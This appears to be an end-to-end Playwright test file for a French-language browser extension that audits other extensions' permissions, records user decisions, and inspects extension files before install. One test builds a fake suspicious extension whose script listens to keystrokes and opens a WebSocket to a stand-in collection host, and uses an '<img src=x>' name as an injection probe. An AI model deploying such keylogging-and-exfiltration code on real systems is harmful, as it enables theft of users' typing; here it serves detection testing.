"""End-to-end test: the real extension, watching real extensions, in a real browser.

Without argument, the independent groups run at the same time, one browser each.
`python tests/e2e.py gallery` runs a single group.
"""

import json
import subprocess
import sys
import tempfile
import traceback
import zipfile
from pathlib import Path

from playwright.sync_api import expect, sync_playwright

from support import CAST, copy_source, launch, reload, write_cast, write_extension

# Four browsers at once, drawing without a graphics card, can keep a click waiting.
PATIENCE = 20_000
expect.set_options(timeout=PATIENCE)


class Session:
    def __init__(self, context, worker, origin, folder, cast):
        self.context, self.worker, self.origin, self.folder, self.cast = context, worker, origin, folder, cast
        self.problems, self.outside = [], []
        context.on("page", self.watch)

    def watch(self, page):
        page.on("pageerror", lambda error: self.problems.append(f"pageerror: {error}"))
        page.on("console", lambda message: message.type == "error" and page.url.startswith("chrome-extension") and self.problems.append(message.text))
        page.on("request", lambda request: page.url.startswith("chrome-extension") and not request.url.startswith(("chrome-extension", "blob:", "data:")) and self.outside.append(request.url))

    def court(self, route="galerie"):
        page = self.context.new_page()
        page.set_viewport_size({"width": 1360, "height": 900})
        page.goto(f"{self.origin}/court/court.html#{route}")
        page.locator("h1").wait_for()
        return page

    def case(self, name):
        page = self.court()
        page.get_by_role("link", name=name, exact=True).click()
        expect(page.locator("h1")).to_have_text(name)
        return page

    def state(self, name):
        """What the browser itself says about one of the invented extensions."""
        return self.worker.evaluate("async (name) => (await chrome.management.getAll()).find((info) => info.name === name) ?? null", name)

    def update(self, name, version, extra):
        write_extension(self.cast[name], name, extra, version)
        reload(self.context, self.state(name)["id"])

    def badge(self, expected):
        self.worker.evaluate("""async (expected) => {
          for (let i = 0; i < 60; i++) {
            if (await chrome.action.getBadgeText({}) === expected) return;
            await new Promise((done) => setTimeout(done, 100));
          }
          throw new Error(`badge is "${await chrome.action.getBadgeText({})}", expected "${expected}"`);
        }""", expected)

    def saved(self, name, expected):
        self.worker.evaluate("""async ([name, expected]) => {
          for (let i = 0; i < 60; i++) {
            if ((await chrome.storage.local.get('settings')).settings?.[name] === expected) return;
            await new Promise((done) => setTimeout(done, 100));
          }
          throw new Error(`setting ${name} was not saved`);
        }""", [name, expected])

    def notified(self, name):
        self.worker.evaluate("""async (id) => {
          for (let i = 0; i < 40; i++) {
            if (Object.hasOwn(await chrome.notifications.getAll(), id)) return;
            await new Promise((done) => setTimeout(done, 100));
          }
          throw new Error(`no notification ${id}`);
        }""", f"case:{self.state(name)['id']}")


POWERFUL = ["Coupon Malin", "Tunnel Fjord VPN", "Coffre à Clés", "Mode Nuit Partout"]


def powerful_ones_wait_first(s):
    s.badge(str(len(POWERFUL)))
    page = s.court()
    expect(page.locator("h1")).to_have_text("4 extensions attendent ta décision")
    expect(page.locator(".accused h3")).to_have_count(4)
    assert set(page.locator(".accused h3").all_inner_texts()) == set(POWERFUL)
    assert page.locator(".accused, .known").count() == len(CAST)
    expect(page.locator(".about h2")).to_have_text("Coupon Malin")
    page.get_by_role("button", name="Extension suivante").click()
    expect(page.locator(".about h2")).to_have_text("Tunnel Fjord VPN")
    page.get_by_role("link", name="Ouvrir le dossier").click()
    expect(page.locator("h1")).to_have_text("Tunnel Fjord VPN")


def hidden_access_is_revealed(s):
    assert s.state("Mode Nuit Partout")["hostPermissions"] == [], "the browser hides it"
    page = s.case("Mode Nuit Partout")
    expect(page.locator(".evidence")).to_contain_text("n’apparaît pas dans la liste des permissions")
    expect(page.locator(".bust")).to_have_attribute("data-eyes", "2")
    for name in ("Un Seul Site", "Recettes Propres"):
        page = s.case(name)
        expect(page.locator(".bust")).to_have_attribute("data-eyes", "1")
    # No other warning may be left unexplained, or an innocent would be accused.
    page = s.court()
    texts = page.evaluate("async () => Object.values((await chrome.storage.local.get('cases')).cases).flatMap(({facts}) => facts.otherWarnings)")
    assert texts == [], texts


def harmless_list_agrees_with_the_browser(s):
    """A permission that makes the browser itself warn can never be called harmless."""
    wrong = s.court().evaluate("""async () => {
      const { HARMLESS } = await import('/lib/permissions.js');
      const found = [];
      for (const name of HARMLESS) {
        const manifest = JSON.stringify({ manifest_version: 3, name: 'x', version: '1', permissions: [name] });
        if ((await chrome.management.getPermissionWarningsByManifest(manifest)).length) found.push(name);
      }
      return found;
    }""")
    assert wrong == [], wrong


def evidence_points_at_the_robot(s):
    page = s.case("Coupon Malin")
    expect(page.get_by_text("Pourrait entrer dans tes comptes")).to_be_visible()
    page.get_by_role("heading", name="Lire tes cookies").hover()
    expect(page.locator(".drawing")).to_have_attribute("data-spot", "nose")
    page.locator("h1").hover()
    expect(page.locator(".drawing")).to_have_attribute("data-spot", "")


# Two pictures of a robot, half a second apart, until it moves or stands still as expected.
WATCH = """async (moving) => {
  const canvas = document.querySelector('.known canvas');
  const picture = () => canvas.getContext('2d').getImageData(0, 0, canvas.width, canvas.height).data;
  let seen = '';
  for (let turn = 0; turn < 16; turn++) {
    const before = picture();
    await new Promise((done) => setTimeout(done, 500));
    const after = picture();
    const drawn = before.some((value) => value);
    const moved = before.some((value, index) => value !== after[index]);
    if (drawn && moved === moving) return;
    seen = `drawn: ${drawn}, moved: ${moved}`;
  }
  throw new Error(seen);
}"""


def robots_move_until_told_not_to(s):
    page = s.court()
    # Without a graphics card, the robots are drawn but stand still.
    software = page.evaluate("async () => new (await import('/studio/renderer.js')).Renderer().software")
    page.evaluate(WATCH, not software)
    settings = s.court("reglages")
    settings.get_by_label("Animer les robots").uncheck()
    s.saved("motion", False)
    s.court().evaluate(WATCH, False)
    settings.get_by_label("Animer les robots").check()
    s.saved("motion", True)


def search_ignores_accents(s):
    page = s.court()
    page.get_by_label("Chercher un nom").fill("CLES")
    expect(page.locator("li:visible h3")).to_have_text(["Coffre à Clés"])
    page.get_by_label("Chercher un nom").fill("zzz")
    expect(page.get_by_text("Aucune extension ne porte ce nom")).to_be_visible()


def popup_shows_the_worst(s):
    page = s.context.new_page()
    page.set_viewport_size({"width": 368, "height": 600})
    page.goto(f"{s.origin}/popup/popup.html")
    expect(page.locator("h1")).to_have_text("4 extensions à juger")
    expect(page.locator(".first h2")).to_have_text("Coupon Malin")
    height = page.evaluate("document.body.getBoundingClientRect().height")
    assert height <= 600, f"popup is {height}px tall"
    with s.context.expect_page() as opened:
        page.locator(".first a").click()
    expect(opened.value.locator("h1")).to_have_text("Coupon Malin")


def pages_are_usable(s):
    check = """() => [...document.querySelectorAll('input, button, a')]
      .filter((node) => !(node.labels?.length || node.getAttribute('aria-label') || node.textContent.trim()))
      .map((node) => node.outerHTML.slice(0, 120))"""
    target = s.state("Coupon Malin")["id"]
    for route in ("galerie", "examiner", "portraits", "reglages", f"dossier/{target}", "dossier/constructor", "nulle-part", "dossier/%"):
        page = s.court(route)
        assert page.evaluate(check) == [], route
        page.set_viewport_size({"width": 360, "height": 800})
        width = page.evaluate("document.documentElement.scrollWidth")
        assert width <= 360, f"{route} overflows on a phone: {width}px"
        page.close()


def keeping_is_written_down(s):
    page = s.case("Mode Nuit Partout")
    page.get_by_label("Pourquoi ?").fill("Repose mes yeux <b>le soir</b>")
    page.get_by_role("button", name="Garder").click()
    expect(page.locator(".decision h2")).to_contain_text("Gardée le")
    expect(page.locator(".history li").first).to_contain_text("Repose mes yeux <b>le soir</b>")
    assert page.locator("main b").count() == 0
    s.badge("3")


def disabling_really_disables(s):
    page = s.case("Tunnel Fjord VPN")
    page.get_by_role("button", name="Désactiver").click()
    expect(page.locator(".decision h2")).to_contain_text("Désactivée le")
    assert s.state("Tunnel Fjord VPN")["enabled"] is False
    expect(page.locator(".history")).to_contain_text("Désactivée")
    s.badge("2")
    page.get_by_role("button", name="Réactiver").click()
    expect(page.locator(".decision h2")).to_contain_text("Gardée le")
    assert s.state("Tunnel Fjord VPN")["enabled"] is True


def cancelled_removal_changes_nothing(s):
    page = s.case("Coupon Malin")
    page.evaluate("() => { chrome.management.uninstall = async () => { throw new Error('User cancelled'); }; }")
    page.get_by_role("button", name="Désinstaller").click()
    expect(page.get_by_role("status")).to_contain_text("annulée")
    expect(page.locator(".decision h2")).to_have_text("Ta décision")
    assert s.state("Coupon Malin")


def quiet_update_leaves_the_ruling(s):
    s.update("Mode Nuit Partout", "1.0.1", {**CAST["Mode Nuit Partout"], "permissions": ["storage"]})
    page = s.case("Mode Nuit Partout")
    expect(page.locator(".history")).to_contain_text("Mise à jour, 1.0.0 vers 1.0.1")
    expect(page.locator(".decision h2")).to_contain_text("Gardée le")


def new_power_reopens_the_case(s):
    s.update("Mode Nuit Partout", "2.0.0", {**CAST["Mode Nuit Partout"], "permissions": ["storage", "history", "cookies"], "host_permissions": ["<all_urls>"]})
    s.badge("2")
    s.notified("Mode Nuit Partout")
    page = s.court()
    expect(page.locator(".accused h3").first).to_have_text("Mode Nuit Partout")
    expect(page.locator(".accused p").first).to_have_text("Affaire rouverte")
    expect(page.locator(".about .reopened")).to_have_text("Affaire rouverte : elle a pris de nouvelles permissions")
    page = s.case("Mode Nuit Partout")
    expect(page.locator(".pair figure")).to_have_count(2)
    robots = page.locator(".pair .bust")
    assert [robots.nth(0).get_attribute("data-ears"), robots.nth(1).get_attribute("data-ears")] == ["0", "2"]
    expect(page.locator(".history li").first).to_contain_text("Nouvelles permissions : cookies, history")


def draft_survives_a_refresh(s):
    page = s.case("Mode Nuit Partout")
    note = page.get_by_label("Pourquoi ?")
    note.press_sequentially("Je vér")
    note.evaluate("(node) => { node.dataset.before = 'yes'; }")
    s.worker.evaluate("(id) => chrome.management.setEnabled(id, false)", s.state("Pause Café")["id"])
    expect(note).not_to_have_attribute("data-before", "yes")
    expect(note).to_be_focused()
    page.keyboard.type("ifie")
    expect(note).to_have_value("Je vérifie")


def settings_export_and_erase(s):
    page = s.court("reglages")
    page.get_by_label("Me prévenir").uncheck()
    s.saved("notify", False)
    page.reload()
    expect(page.get_by_label("Me prévenir")).not_to_be_checked()
    with page.expect_download() as download:
        page.get_by_role("button", name="Exporter").click()
    path = s.folder / "export.json"
    download.value.save_as(path)
    data = json.loads(path.read_text(encoding="utf-8"))
    assert data["format"] == "extension-judge" and len(data["cases"]) == len(CAST)
    page.get_by_role("button", name="Tout effacer").click()
    page.get_by_role("button", name="Confirmer, tout effacer").click()
    expect(page.get_by_role("status")).to_contain_text("Casiers effacés")
    page = s.case("Mode Nuit Partout")
    expect(page.locator(".history li")).to_have_count(1)
    assert len(s.state("Mode Nuit Partout")["permissions"]) > 0, "extensions must not be touched"


def choose(page, path):
    page.locator("#file").set_input_files(path)


def file_is_judged_before_install(s):
    path = s.folder / "suspecte.zip"
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as bundle:
        bundle.writestr("manifest.json", json.dumps({"manifest_version": 3, "name": "<img src=x> Offres", "version": "3.2", "permissions": ["cookies"], "host_permissions": ["<all_urls>"],
                                                     "optional_permissions": ["history"], "content_scripts": [{"matches": ["<all_urls>"], "js": ["page.js"]}]}))
        bundle.writestr("page.js", "document.addEventListener('keyup', send);\nnew WebSocket('wss://collecte.example/k');\n")
    page = s.court("examiner")
    choose(page, path)
    expect(page.locator("h2.name")).to_have_text("<img src=x> Offres")
    expect(page.locator(".evidence")).to_contain_text("Écoute le clavier dans les pages")
    expect(page.locator(".evidence")).to_contain_text("page.js, ligne 1")
    expect(page.locator(".identity")).to_contain_text("collecte.example")
    expect(page.locator(".identity")).to_contain_text("history")
    assert page.locator("main img").count() == 0


def file_packed_by_chrome_is_verified(s):
    """The .crx comes from Chrome itself, so our reader is checked against the real format."""
    folder = write_extension(s.folder / "packed", "Paquet Signé", {"permissions": ["storage"]})
    program = s.playwright.chromium.executable_path
    subprocess.run([program, f"--pack-extension={folder}", f"--user-data-dir={s.folder / 'pack-profile'}", "--no-message-box", "--headless=new", "--no-sandbox"], timeout=60, capture_output=True)
    path = folder.with_suffix(".crx")
    assert path.is_file(), "Chrome did not pack the extension"
    page = s.court("examiner")
    choose(page, path)
    expect(page.locator("h2.name")).to_have_text("Paquet Signé")
    expect(page.locator(".identity")).to_contain_text("Valide")
    data = bytearray(path.read_bytes())
    data[data.index(b"PK\x03\x04") + 10] ^= 1
    path.write_bytes(data)
    choose(page, path)
    expect(page.locator(".evidence")).to_contain_text("Signature invalide")


def wrong_file_is_explained(s):
    path = s.folder / "photo.zip"
    path.write_bytes(b"not a zip at all, only some words in a file")
    page = s.court("examiner")
    choose(page, path)
    expect(page.get_by_role("alert")).to_have_text("Ce fichier n’est pas une extension")


def works_without_3d(s):
    page = s.court()
    assert page.evaluate("document.createElement('canvas').getContext('webgl2')") is None
    assert page.locator("canvas").count() == 0
    expect(page.locator(".accused h3")).to_have_count(4)
    expect(page.locator(".known .plain")).to_have_count(len(CAST) - 4)
    page = s.case("Coupon Malin")
    expect(page.locator('.plain [data-level="2"]')).not_to_have_count(0)
    expect(page.locator(".evidence")).to_contain_text("Lire tes cookies")


def nothing_leaves_the_browser(s):
    assert s.outside == [], s.outside
    page = s.court()
    assert page.evaluate("fetch('https://example.com/').then(() => false, () => true)"), "the content security policy should block every connection"
    s.problems[:] = [text for text in s.problems if "example.com" not in text and "Content Security Policy" not in text]
    assert s.problems == [], s.problems


GROUPS = {
    "gallery": [powerful_ones_wait_first, hidden_access_is_revealed, harmless_list_agrees_with_the_browser, evidence_points_at_the_robot, robots_move_until_told_not_to, search_ignores_accents, popup_shows_the_worst, pages_are_usable],
    "record": [keeping_is_written_down, disabling_really_disables, cancelled_removal_changes_nothing, quiet_update_leaves_the_ruling,
               new_power_reopens_the_case, draft_survives_a_refresh, settings_export_and_erase],
    "files": [file_is_judged_before_install, file_packed_by_chrome_is_verified, wrong_file_is_explained],
    "plain": [works_without_3d, popup_shows_the_worst, pages_are_usable],
}
# The pages must also work for people who turned animations off, or without a graphics card.
OPTIONS = {"record": {"reduced_motion": "reduce"}, "plain": {"flags": ["--disable-3d-apis"]}}


def run_group(group: str) -> int:
    failed = 0
    steps = [*GROUPS[group], nothing_leaves_the_browser]
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as name, sync_playwright() as playwright:
        folder = Path(name).resolve()
        cast = write_cast(folder)
        context, worker, origin = launch(playwright, folder / "profile", copy_source(folder / "judge"), cast.values(), **OPTIONS.get(group, {}))
        context.set_default_timeout(PATIENCE)
        session = Session(context, worker, origin, folder, cast)
        session.playwright = playwright
        for step in steps:
            name = f"{group}: {step.__name__.replace('_', ' ')}"
            try:
                step(session)
                print(f"ok    {name}")
            except Exception as error:
                failed += 1
                line = next((frame.lineno for frame in reversed(traceback.extract_tb(error.__traceback__)) if frame.filename == __file__), "?")
                print(f"FAIL  {name} (line {line})\n{str(error)[:1500]}")
            for page in context.pages[1:]:
                page.close()
        context.close()
    print(f"{group}: {len(steps) - failed} passed, {failed} failed\n")
    return 1 if failed else 0


def main() -> int:
    if len(sys.argv) > 1:
        return run_group(sys.argv[1])
    runs = [subprocess.Popen([sys.executable, __file__, group], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding="utf-8", errors="replace") for group in GROUPS]
    for run in runs:
        print(run.communicate()[0], end="")
    return max(run.returncode for run in runs)


if __name__ == "__main__":
    sys.exit(main())
